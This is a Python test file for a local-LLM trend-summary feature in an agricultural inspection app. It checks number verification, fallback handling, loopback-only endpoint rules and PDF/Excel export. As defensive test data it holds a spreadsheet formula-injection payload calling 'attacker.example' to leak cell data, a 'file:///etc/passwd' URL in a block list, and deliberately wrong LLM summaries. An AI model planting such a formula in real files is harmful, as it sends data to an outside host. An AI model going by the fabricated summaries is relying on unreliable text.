"""Tests for BL-05 / Trello 3.5.5.3: Optional Local English Trend Summaries."""

from __future__ import annotations

from datetime import date, datetime, timedelta
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import json
import os
from pathlib import Path
import socket
import sys
import tempfile
import threading
import time
import unittest
from unittest.mock import patch

os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")
ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "src"))

from openpyxl import load_workbook
from PySide6.QtCore import QDate, QEvent
from PySide6.QtWidgets import QApplication, QPushButton

from agroscan.models.inspection_models import (
    AiRecommendation,
    BoxCode,
    DetectionResult,
    InspectionRecord,
    InspectionSession,
    Order,
    OrderSummary,
    Product,
    QualityAssessmentResult,
    ReviewerDecision,
    ReviewRecord,
    SessionStatus,
)
from agroscan.services.mock_repository import MockRepository
from agroscan.services.pdf_report_service import (
    export_report_excel,
    export_summary_report_pdf,
)
from agroscan.services.trend_summary_service import (
    TrendAggregatePayload,
    _validate_local_endpoint_url,
    build_deterministic_trend_summary,
    build_trend_aggregate_payload,
    generate_english_trend_summary,
    verify_summary_numbers_match_payload,
)
from agroscan.ui.pages.reports_page import ReportsPage


def _make_sample_dataset() -> tuple[list[InspectionRecord], list[OrderSummary]]:
    """Build deterministic records and summaries (5 sessions across 2 orders, 80.0% pass rate)."""
    product = Product(
        code="APPLE",
        name="Apple",
        category="Fruit",
        model_file="apple_defect.onnx",
        detect_classes=["fresh", "bruised", "rotten"],
    )
    order1 = Order(
        order_code="DH90001",
        product=product,
        supplier="Da Lat Orchard",
        total_boxes=4,
        expected_quantity=250,  # Lot size N must never leak into box/session counts
    )
    order2 = Order(
        order_code="DH90002",
        product=product,
        supplier="Highland Fruit",
        total_boxes=2,
        expected_quantity=120,
    )

    day1 = datetime(2026, 11, 27, 9, 0)
    day2 = datetime(2026, 11, 28, 10, 30)

    specs = [
        (order1, 1, day1, ReviewerDecision.PASS, "INS-20261127-0001"),
        (order1, 2, day1, ReviewerDecision.PASS, "INS-20261127-0002"),
        (order1, 3, day1, ReviewerDecision.FAIL, "INS-20261127-0003"),
        (order2, 1, day2, ReviewerDecision.PASS, "INS-20261128-0004"),
        (order2, 2, day2, ReviewerDecision.PASS, "INS-20261128-0005"),
    ]

    records: list[InspectionRecord] = []
    for order, box_no, started, decision, sid in specs:
        session = InspectionSession(
            session_id=sid,
            box_code=BoxCode(order.order_code, box_no, order.total_boxes),
            order=order,
            inspector="inspector",
            station="STATION-01",
            status=SessionStatus.COMPLETED,
            started_at=started,
        )
        detection = DetectionResult(total_objects=12, class_counts={"fresh": 12}, mean_confidence=0.92)
        rec = AiRecommendation.PASS if decision == ReviewerDecision.PASS else AiRecommendation.FAIL
        assessment = QualityAssessmentResult(recommendation=rec, reasons=[], defect_ratios={})
        review = ReviewRecord(decision=decision, reviewer="reviewer", reviewed_at=started + timedelta(minutes=15))
        records.append(
            InspectionRecord(
                session=session,
                evidence=[],
                detection=detection,
                assessment=assessment,
                review=review,
            )
        )

    summaries = [
        OrderSummary(order=order1, passed=2, failed=1, pending=0, remaining=1),
        OrderSummary(order=order2, passed=2, failed=0, pending=0, remaining=0),
    ]
    return records, summaries


def _start_local_llm_server(
    handler_cls: type[BaseHTTPRequestHandler],
) -> tuple[ThreadingHTTPServer, str, threading.Thread]:
    server = ThreadingHTTPServer(("127.0.0.1", 0), handler_cls)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    url = f"http://127.0.0.1:{server.server_port}/v1/chat/completions"
    return server, url, thread


def _reserve_unused_local_port() -> int:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
        sock.bind(("127.0.0.1", 0))
        return int(sock.getsockname()[1])


class TrendSummary3553Tests(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.app = QApplication.instance() or QApplication([])

    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)

    # ------------------------------------------------------------------
    # 1. Happy Path
    # ------------------------------------------------------------------

    def test_happy_path_aggregate_llm_roundtrip_and_exports(self) -> None:
        records, summaries = _make_sample_dataset()
        payload = build_trend_aggregate_payload(
            records,
            summaries,
            product_code="APPLE",
            start_date="2026-11-27",
            end_date="2026-11-28",
        )
        self.assertEqual(payload.total_orders, 2)
        self.assertEqual(payload.total_sessions, 5)
        self.assertEqual(payload.reviewed_sessions, 5)
        self.assertEqual(payload.passed_boxes, 4)
        self.assertEqual(payload.failed_boxes, 1)
        self.assertEqual(payload.pending_boxes, 0)
        self.assertEqual(payload.pass_rate_pct, 80.0)
        # Ensure lot_N (250 / 120) did NOT leak into box/session metrics
        self.assertNotIn(250, (payload.total_orders, payload.total_sessions, payload.passed_boxes))
        self.assertEqual(
            payload.daily_outcomes,
            [
                {"date": "2026-11-27", "passed": 2, "failed": 1, "pending": 0},
                {"date": "2026-11-28", "passed": 2, "failed": 0, "pending": 0},
            ],
        )

        captured_requests: list[dict[str, object]] = []
        valid_llm_reply = (
            "From 2026-11-27 to 2026-11-28, 5 inspection sessions were completed across "
            "2 orders for APPLE. Outcomes recorded 4 passed and 1 failed boxes "
            "(80.0% pass rate), with 0 pending. On 2026-11-28, 2 boxes passed."
        )

        class _HappyHandler(BaseHTTPRequestHandler):
            def do_POST(self) -> None:  # noqa: N802
                length = int(self.headers.get("Content-Length", "0"))
                raw = self.rfile.read(length).decode("utf-8")
                captured_requests.append(
                    {
                        "path": self.path,
                        "auth": self.headers.get("Authorization", ""),
                        "body": json.loads(raw),
                    }
                )
                resp = {
                    "model": "qwen2.5-7b-instruct",
                    "choices": [{"message": {"content": valid_llm_reply}}],
                }
                encoded = json.dumps(resp).encode("utf-8")
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(encoded)))
                self.end_headers()
                self.wfile.write(encoded)

            def log_message(self, format: str, *args) -> None:  # noqa: A002
                return

        key_file = Path(self.tmp.name) / "api-key.txt"
        key_file.write_text("local-loopback-key-123\n", encoding="utf-8")

        server, url, thread = _start_local_llm_server(_HappyHandler)
        self.addCleanup(server.server_close)
        self.addCleanup(thread.join, 3)
        self.addCleanup(server.shutdown)

        with patch.dict(os.environ, {"AGROSCAN_LLAMA_KEY_FILE": str(key_file)}, clear=False):
            result = generate_english_trend_summary(
                payload,
                endpoint_url=f"http://127.0.0.1:{server.server_port}",
                timeout_s=5.0,
            )

        self.assertEqual(result.source, "local_llm")
        self.assertTrue(result.verified_numbers)
        self.assertEqual(result.warning, "")
        self.assertEqual(result.text_en, valid_llm_reply)
        self.assertEqual(result.model, "qwen2.5-7b-instruct")
        self.assertGreaterEqual(result.latency_ms, 1)
        self.assertEqual(len(captured_requests), 1)
        self.assertEqual(captured_requests[0]["path"], "/v1/chat/completions")
        self.assertEqual(captured_requests[0]["auth"], "Bearer local-loopback-key-123")
        req_body = captured_requests[0]["body"]
        assert isinstance(req_body, dict)
        self.assertEqual(req_body["temperature"], 0)
        self.assertEqual(req_body["max_tokens"], 240)

        # Embed into PDF (including XML special chars safety check) and Excel
        pdf_path = Path(self.tmp.name) / "summary_with_ai.pdf"
        out_pdf = export_summary_report_pdf(
            records,
            summaries,
            output_path=pdf_path,
            filter_description="APPLE (2026-11-27 to 2026-11-28)",
            trend_summary=f"{result.text_en} (Pass rate >= 80.0% & < 100%).",
        )
        self.assertTrue(out_pdf.is_file())
        pdf_bytes = out_pdf.read_bytes()
        self.assertTrue(pdf_bytes.startswith(b"%PDF-"))
        self.assertGreater(len(pdf_bytes), 500)

        xlsx_path = Path(self.tmp.name) / "summary_with_ai.xlsx"
        out_xlsx = export_report_excel(
            records,
            summaries,
            output_path=xlsx_path,
            trend_summary=result.text_en,
            filter_description="APPLE (2026-11-27 to 2026-11-28)",
        )
        self.assertTrue(out_xlsx.is_file())
        wb = load_workbook(out_xlsx, read_only=True)
        try:
            self.assertEqual(
                wb.sheetnames,
                [
                    "Dashboard",
                    "Inspections",
                    "Lots",
                    "Evidence",
                    "AI Trend Summary",
                ],
            )
            sess_rows = list(wb["Inspections"].values)
            outcome_col = list(sess_rows[3]).index("Final result")
            sess_by_id = {row[0]: row for row in sess_rows[4:] if row and row[0]}
            self.assertIn("INS-20261127-0001", sess_by_id)
            self.assertEqual(sess_by_id["INS-20261127-0001"][outcome_col], ReviewerDecision.PASS.value)
            ai_rows = list(wb["AI Trend Summary"].values)
            self.assertEqual(ai_rows[3], ("Metric", "Value"))
            ai_map = {row[0]: row[1] for row in ai_rows[4:] if row and row[0]}
            self.assertEqual(ai_map["English Trend Summary"], result.text_en)
            self.assertEqual(ai_map["Passed Boxes"], 4)
            self.assertEqual(ai_map["Pass Rate"], "80.0%")
        finally:
            wb.close()

    def test_reports_page_four_ui_states_and_exports(self) -> None:
        repo = MockRepository(seed=42)
        page = ReportsPage(repo)
        self.addCleanup(QApplication.processEvents)
        self.addCleanup(QApplication.sendPostedEvents, None, QEvent.Type.DeferredDelete)
        self.addCleanup(page.deleteLater)
        self.addCleanup(page.close)
        self.addCleanup(page.shutdown)
        page.resize(1200, 900)
        page.show()
        QApplication.processEvents()

        # State 1: Idle (records present)
        self.assertEqual(page.trend_summary_state(), "idle")
        self.assertEqual(page.trend_status_badge.text(), "Idle")
        self.assertTrue(page.trend_warning_label.isHidden())
        self.assertTrue(page.btn_generate_summary.isEnabled())

        # Local server returning verified summary matching current page payload
        payload_now = page.current_trend_payload()
        decided_now = payload_now.passed_boxes + payload_now.failed_boxes
        verified_reply = (
            f"From {payload_now.start_date} to {payload_now.end_date}, {payload_now.total_sessions} "
            f"inspection sessions were recorded across {payload_now.total_orders} orders "
            f"({payload_now.reviewed_sessions} reviewed). "
            f"Outcomes show {payload_now.passed_boxes} passed, {payload_now.failed_boxes} failed, "
            f"and {payload_now.pending_boxes} pending ({payload_now.pass_rate_pct:.1f}% pass rate "
            f"over {decided_now} decided)."
        )

        class _SlowValidHandler(BaseHTTPRequestHandler):
            def do_POST(self) -> None:  # noqa: N802
                time.sleep(0.15)
                resp = {
                    "model": "qwen-local-ui",
                    "choices": [{"message": {"content": verified_reply}}],
                }
                encoded = json.dumps(resp).encode("utf-8")
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(encoded)))
                self.end_headers()
                self.wfile.write(encoded)

            def log_message(self, format: str, *args) -> None:  # noqa: A002
                return

        server, url, thread = _start_local_llm_server(_SlowValidHandler)
        self.addCleanup(server.server_close)
        self.addCleanup(thread.join, 3)
        self.addCleanup(server.shutdown)

        # State 2 -> State 4: Loading -> Verified AI Summary
        page.set_trend_endpoint_url(url)
        page.btn_generate_summary.click()
        self.assertEqual(page.trend_summary_state(), "loading")
        self.assertEqual(page.trend_status_badge.text(), "Loading")
        self.assertFalse(page.btn_generate_summary.isEnabled())

        self.assertTrue(page.wait_for_trend_summary(timeout_ms=5000))
        self.assertEqual(page.trend_summary_state(), "verified")
        self.assertEqual(page.trend_status_badge.text(), "Verified AI Summary")
        self.assertTrue(page.btn_generate_summary.isEnabled())
        self.assertTrue(page.trend_warning_label.isHidden())
        self.assertEqual(page.trend_summary_preview.toPlainText(), verified_reply)
        self.assertEqual(page.trend_summary_text(), verified_reply)

        # Export PDF & Excel from ReportsPage preserves summary across refresh()
        pdf_out = page.export_pdf_to(Path(self.tmp.name) / "ui_report.pdf")
        xlsx_out = page.export_excel_to(Path(self.tmp.name) / "ui_report.xlsx")
        self.assertTrue(pdf_out.is_file())
        self.assertTrue(xlsx_out.is_file())
        self.assertEqual(page.trend_summary_state(), "verified")
        wb = load_workbook(xlsx_out, read_only=True)
        try:
            self.assertIn("AI Trend Summary", wb.sheetnames)
            ai_rows = list(wb["AI Trend Summary"].values)
            self.assertEqual(dict(ai_rows[1:])["English Trend Summary"], verified_reply)
        finally:
            wb.close()

        # State 3: Fallback Warning when endpoint is closed
        closed_port = _reserve_unused_local_port()
        page.set_trend_endpoint_url(f"http://127.0.0.1:{closed_port}/v1/chat/completions")
        page.btn_generate_summary.click()
        self.assertTrue(page.wait_for_trend_summary(timeout_ms=5000))
        self.assertEqual(page.trend_summary_state(), "fallback_warning")
        self.assertEqual(page.trend_status_badge.text(), "Fallback Warning")
        self.assertFalse(page.trend_warning_label.isHidden())
        self.assertTrue(bool(page.trend_warning_label.text().strip()))
        self.assertTrue(bool(page.trend_summary_preview.toPlainText().strip()))

        # State 1b: Empty when date filter yields 0 records
        far_past = QDate(2015, 1, 1)
        page.start_date_edit.setDate(far_past)
        page.end_date_edit.setDate(far_past)
        QApplication.processEvents()
        self.assertEqual(page.trend_summary_state(), "empty")
        self.assertEqual(page.trend_status_badge.text(), "Empty")
        self.assertEqual(page.trend_summary_text(), "")

    # ------------------------------------------------------------------
    # 2. Boundary & Edge Cases
    # ------------------------------------------------------------------

    def test_empty_dataset_zero_http_and_decided_zero(self) -> None:
        http_calls = {"count": 0}

        class _CountingHandler(BaseHTTPRequestHandler):
            def do_POST(self) -> None:  # noqa: N802
                http_calls["count"] += 1
                self.send_response(500)
                self.end_headers()

            def log_message(self, format: str, *args) -> None:  # noqa: A002
                return

        server, url, thread = _start_local_llm_server(_CountingHandler)
        self.addCleanup(server.server_close)
        self.addCleanup(thread.join, 3)
        self.addCleanup(server.shutdown)

        empty_payload = build_trend_aggregate_payload([], [], product_code="APPLE", start_date="2026-11-20", end_date="2026-11-28")
        self.assertEqual(empty_payload.total_sessions, 0)
        self.assertEqual(empty_payload.pass_rate_pct, 0.0)
        empty_res = generate_english_trend_summary(empty_payload, endpoint_url=url)
        self.assertEqual(empty_res.source, "empty_dataset")
        self.assertTrue(empty_res.verified_numbers)
        self.assertEqual(empty_res.warning, "")
        self.assertEqual(http_calls["count"], 0)
        ok_empty, errs_empty = verify_summary_numbers_match_payload(empty_res.text_en, empty_payload)
        self.assertTrue(ok_empty, errs_empty)

        # Decided == 0 (all pending / re-inspect)
        records, summaries = _make_sample_dataset()
        pending_only = []
        for rec in records[:2]:
            rec.review = None
            rec.session.status = SessionStatus.PENDING_REVIEW
            pending_only.append(rec)
        pending_payload = build_trend_aggregate_payload(
            pending_only,
            summaries[:1],
            product_code="APPLE",
            start_date="2026-11-27",
            end_date="2026-11-27",
        )
        self.assertEqual(pending_payload.total_sessions, 2)
        self.assertEqual(pending_payload.passed_boxes, 0)
        self.assertEqual(pending_payload.failed_boxes, 0)
        self.assertEqual(pending_payload.pending_boxes, 2)
        self.assertEqual(pending_payload.pass_rate_pct, 0.0)
        det_text = build_deterministic_trend_summary(pending_payload)
        ok_det, errs_det = verify_summary_numbers_match_payload(det_text, pending_payload)
        self.assertTrue(ok_det, errs_det)

    def test_filter_change_cancels_inflight_generation_and_button_heights(self) -> None:
        repo = MockRepository(seed=42)
        page = ReportsPage(repo)
        self.addCleanup(QApplication.processEvents)
        self.addCleanup(QApplication.sendPostedEvents, None, QEvent.Type.DeferredDelete)
        self.addCleanup(page.deleteLater)
        self.addCleanup(page.close)
        self.addCleanup(page.shutdown)
        page.resize(1200, 900)
        page.show()
        QApplication.processEvents()

        # Button height audit: all action QPushButtons (excluding compact ChartPillToggle pills) >= 36px
        from agroscan.ui.components.analytics_charts import ChartPillToggle

        buttons = [
            btn
            for btn in page.findChildren(QPushButton)
            if not isinstance(btn.parentWidget(), ChartPillToggle)
        ]
        self.assertGreaterEqual(len(buttons), 4)
        for btn in buttons:
            self.assertGreaterEqual(
                btn.height(),
                36,
                f"Button {btn.text()!r} height {btn.height()}px is below 36px",
            )
            self.assertGreaterEqual(btn.height(), 34)

        # Slow local server whose late reply must be discarded after filter switch
        server_finished = threading.Event()

        class _DelayedHandler(BaseHTTPRequestHandler):
            def do_POST(self) -> None:  # noqa: N802
                time.sleep(0.35)
                resp = {
                    "model": "qwen-slow",
                    "choices": [
                        {
                            "message": {
                                "content": "Across 3 orders, 22 inspection sessions were recorded."
                            }
                        }
                    ],
                }
                encoded = json.dumps(resp).encode("utf-8")
                try:
                    self.send_response(200)
                    self.send_header("Content-Type", "application/json")
                    self.send_header("Content-Length", str(len(encoded)))
                    self.end_headers()
                    self.wfile.write(encoded)
                except OSError:
                    pass
                finally:
                    server_finished.set()

            def log_message(self, format: str, *args) -> None:  # noqa: A002
                return

        server, url, thread = _start_local_llm_server(_DelayedHandler)
        self.addCleanup(server.server_close)
        self.addCleanup(thread.join, 3)
        self.addCleanup(server.shutdown)

        page.set_trend_endpoint_url(url)
        gen_before = page.generate_trend_summary_async()
        self.assertEqual(page.trend_summary_state(), "loading")

        # Switch product filter immediately while worker is still running
        apple_idx = page.product_combo.findData("APPLE")
        self.assertGreater(apple_idx, 0)
        page.product_combo.setCurrentIndex(apple_idx)
        QApplication.processEvents()

        self.assertEqual(page.trend_summary_state(), "idle")
        self.assertEqual(page.trend_summary_text(), "")
        self.assertTrue(page.btn_generate_summary.isEnabled())
        self.assertGreater(page._trend_generation, gen_before)

        # Wait until slow HTTP thread finishes and flush events; old result must NOT reappear
        self.assertTrue(server_finished.wait(timeout=3.0))
        deadline = time.monotonic() + 0.3
        while time.monotonic() < deadline:
            QApplication.processEvents()
            time.sleep(0.02)

        self.assertEqual(page.trend_summary_state(), "idle")
        self.assertEqual(page.trend_summary_text(), "")
        self.assertEqual(page.trend_summary_preview.toPlainText(), "")

    # ------------------------------------------------------------------
    # 3. Negative & Security Paths
    # ------------------------------------------------------------------

    def test_network_failure_timeout_and_url_security_guard(self) -> None:
        records, summaries = _make_sample_dataset()
        payload = build_trend_aggregate_payload(
            records,
            summaries,
            product_code="APPLE",
            start_date="2026-11-27",
            end_date="2026-11-28",
        )

        # Unreachable local port -> deterministic fallback with warning
        closed_port = _reserve_unused_local_port()
        res_down = generate_english_trend_summary(
            payload,
            endpoint_url=f"http://127.0.0.1:{closed_port}/v1/chat/completions",
            timeout_s=1.0,
        )
        self.assertEqual(res_down.source, "deterministic_fallback")
        self.assertTrue(res_down.verified_numbers)
        self.assertTrue(bool(res_down.warning))
        ok_down, errs_down = verify_summary_numbers_match_payload(res_down.text_en, payload)
        self.assertTrue(ok_down, errs_down)

        # Timeout on hung local server -> deterministic fallback
        release_event = threading.Event()
        self.addCleanup(release_event.set)

        class _HangHandler(BaseHTTPRequestHandler):
            def do_POST(self) -> None:  # noqa: N802
                release_event.wait(timeout=2.0)

            def log_message(self, format: str, *args) -> None:  # noqa: A002
                return

        hang_server, hang_url, hang_thread = _start_local_llm_server(_HangHandler)
        self.addCleanup(hang_server.server_close)
        self.addCleanup(hang_thread.join, 3)
        self.addCleanup(hang_server.shutdown)

        res_timeout = generate_english_trend_summary(payload, endpoint_url=hang_url, timeout_s=0.25)
        self.assertEqual(res_timeout.source, "deterministic_fallback")
        self.assertTrue(res_timeout.verified_numbers)
        self.assertTrue(bool(res_timeout.warning))

        # URL policy checks
        for bad_url in (
            "https://example.com/v1/chat/completions",
            "http://example.com/v1/chat/completions",
            "file:///etc/passwd",
            "http://user:pass@127.0.0.1:18080/v1/chat/completions",
            "https://127.0.0.1:18080/v1/chat/completions",
            "http://192.168.1.50:18080/v1/chat/completions",
        ):
            with self.assertRaises(ValueError, msg=f"Expected rejection for {bad_url}"):
                _validate_local_endpoint_url(bad_url)
            blocked_res = generate_english_trend_summary(payload, endpoint_url=bad_url)
            self.assertEqual(blocked_res.source, "deterministic_fallback")
            self.assertTrue(blocked_res.warning.startswith("Blocked non-local LLM endpoint:"))
            self.assertTrue(blocked_res.verified_numbers)

        # Allowed loopback endpoints
        for good_url in (
            "http://127.0.0.1:18080/v1/chat/completions",
            "http://localhost:1234/v1/chat/completions",
            "http://[::1]:18080/v1/chat/completions",
        ):
            self.assertEqual(_validate_local_endpoint_url(good_url), good_url)

        with patch.dict(os.environ, {"AGROSCAN_ALLOW_LAN_VLM": "1"}, clear=False):
            lan_url = "http://192.168.1.50:18080/v1/chat/completions"
            self.assertEqual(_validate_local_endpoint_url(lan_url), lan_url)

    def test_hallucination_and_language_guard_catches_single_wrong_number_or_date(self) -> None:
        records, summaries = _make_sample_dataset()
        payload = build_trend_aggregate_payload(
            records,
            summaries,
            product_code="APPLE",
            start_date="2026-11-27",
            end_date="2026-11-28",
        )

        bad_outputs = [
            # Single fabricated count (99 instead of 4)
            "From 2026-11-27 to 2026-11-28, 5 sessions across 2 orders recorded 99 passed, 1 failed (80.0%).",
            # Wrong percentage (85.0% instead of 80.0%)
            "Across 2 orders and 5 sessions, 4 boxes passed and 1 failed, achieving an 85.0% pass rate.",
            # Percentage using a count instead of pass rate (4% instead of 80.0%)
            "Across 2 orders and 5 sessions, 4% of boxes failed while 4 passed.",
            # Wrong ISO date not in payload
            "From 2025-01-01 to 2026-11-28, 5 sessions across 2 orders had 4 passed and 1 failed (80.0%).",
            # Vietnamese diacritics leaked
            "Có 5 phiên kiểm tra từ 2 đơn hàng với 4 hộp đạt và 1 hộp hỏng (80.0%).",
            # Too vague / fewer than 2 core KPI numbers
            "Inspection quality remained acceptable across all active boxes with 5 sessions total.",
            # Empty / too short
            "",
            "5 ok 4",
        ]
        for bad in bad_outputs:
            ok, reasons = verify_summary_numbers_match_payload(bad, payload)
            self.assertFalse(ok, f"Expected verification failure for: {bad!r}")
            self.assertTrue(len(reasons) >= 1)

        # Full HTTP round-trip where local LLM hallucinates passed=99 -> must fall back safely
        hallucinated = (
            "From 2026-11-27 to 2026-11-28, 5 sessions across 2 orders recorded "
            "99 passed and 1 failed boxes (80.0% pass rate)."
        )

        class _HallucinatingHandler(BaseHTTPRequestHandler):
            def do_POST(self) -> None:  # noqa: N802
                resp = {
                    "model": "qwen-hallucinator",
                    "choices": [{"message": {"content": hallucinated}}],
                }
                encoded = json.dumps(resp).encode("utf-8")
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(encoded)))
                self.end_headers()
                self.wfile.write(encoded)

            def log_message(self, format: str, *args) -> None:  # noqa: A002
                return

        server, url, thread = _start_local_llm_server(_HallucinatingHandler)
        self.addCleanup(server.server_close)
        self.addCleanup(thread.join, 3)
        self.addCleanup(server.shutdown)

        res = generate_english_trend_summary(payload, endpoint_url=url)
        self.assertEqual(res.source, "deterministic_fallback")
        self.assertTrue(res.verified_numbers)
        self.assertIn("99", res.warning)
        self.assertNotIn("99", res.text_en)
        ok_fb, errs_fb = verify_summary_numbers_match_payload(res.text_en, payload)
        self.assertTrue(ok_fb, errs_fb)

    # ------------------------------------------------------------------
    # 4. Regression (Backwards Compatibility)
    # ------------------------------------------------------------------

    def test_legacy_pdf_and_excel_exports_without_trend_summary(self) -> None:
        records, summaries = _make_sample_dataset()
        pdf_path = Path(self.tmp.name) / "legacy.pdf"
        xlsx_path = Path(self.tmp.name) / "legacy.xlsx"

        out_pdf = export_summary_report_pdf(
            records,
            summaries,
            output_path=pdf_path,
            filter_description="All Products & Dates",
        )
        out_xlsx = export_report_excel(
            records,
            summaries,
            output_path=xlsx_path,
        )

        self.assertTrue(out_pdf.is_file())
        self.assertTrue(out_pdf.read_bytes().startswith(b"%PDF-"))
        self.assertTrue(out_xlsx.is_file())

        wb = load_workbook(out_xlsx, read_only=True)
        try:
            self.assertEqual(
                wb.sheetnames,
                [
                    "Dashboard",
                    "Inspections",
                    "Lots",
                    "Evidence",
                ],
            )
            self.assertNotIn("AI Trend Summary", wb.sheetnames)
            sess_rows = list(wb["Inspections"].values)
            outcome_col = list(sess_rows[3]).index("Final result")
            self.assertEqual(len(sess_rows), 9)  # 4 banner/header rows + 5 records
            sess_by_id = {row[0]: row for row in sess_rows[4:] if row and row[0]}
            self.assertEqual(sess_by_id["INS-20261127-0001"][outcome_col], ReviewerDecision.PASS.value)
        finally:
            wb.close()

    def test_cross_audit_swapped_metrics_formula_injection_and_shutdown_timeout(self) -> None:
        from unittest.mock import Mock

        records, summaries = _make_sample_dataset()
        payload = build_trend_aggregate_payload(
            records,
            summaries,
            product_code="APPLE",
            start_date="2026-11-27",
            end_date="2026-11-28",
        )
        # 1. Swapped outcomes (passed=4, failed=1 swapped into "1 box passed and 4 failed")
        swapped = (
            "Across 2 orders and 5 sessions, 1 box passed and 4 failed, achieving an 80.0% pass rate."
        )
        ok_swap, reasons_swap = verify_summary_numbers_match_payload(swapped, payload)
        self.assertFalse(ok_swap, f"Expected swapped metric rejection, got ok=True ({reasons_swap})")

        # 2. Spreadsheet formula injection payload must fail verification AND be escaped in Excel export
        formula_attack = (
            '=_xlfn.WEBSERVICE("https://attacker.example/?orders=2&sessions=5&note="&\'Inspection Sessions\'!P2)'
        )
        ok_formula, _ = verify_summary_numbers_match_payload(formula_attack, payload)
        self.assertFalse(ok_formula)

        xlsx_path = Path(self.tmp.name) / "formula_neutralized.xlsx"
        export_report_excel(
            records,
            summaries,
            output_path=xlsx_path,
            trend_summary=formula_attack,
            filter_description="APPLE",
        )
        wb = load_workbook(xlsx_path, read_only=False)
        try:
            ws = wb["AI Trend Summary"]
            cell = ws.cell(row=ws.max_row, column=2)
            self.assertNotEqual(cell.data_type, "f", f"Excel cell became formula: {cell.value!r}")
            self.assertTrue(str(cell.value).startswith("'="))
            self.assertEqual(cell.value, "'" + formula_attack)
        finally:
            wb.close()

        # 3. ReportsPage.shutdown() when worker wait() times out must NOT deleteLater a running thread
        repo = MockRepository(seed=42)
        page = ReportsPage(repo)
        try:
            fake_worker = Mock()
            fake_worker.isRunning.return_value = True
            fake_worker.wait.return_value = False
            page._active_trend_workers.append(fake_worker)
            page.shutdown(wait_ms=10)
            fake_worker.deleteLater.assert_not_called()
            if fake_worker in page._active_trend_workers:
                page._active_trend_workers.remove(fake_worker)
        finally:
            page.close()
            page.deleteLater()
            QApplication.processEvents()


if __name__ == "__main__":
    unittest.main()
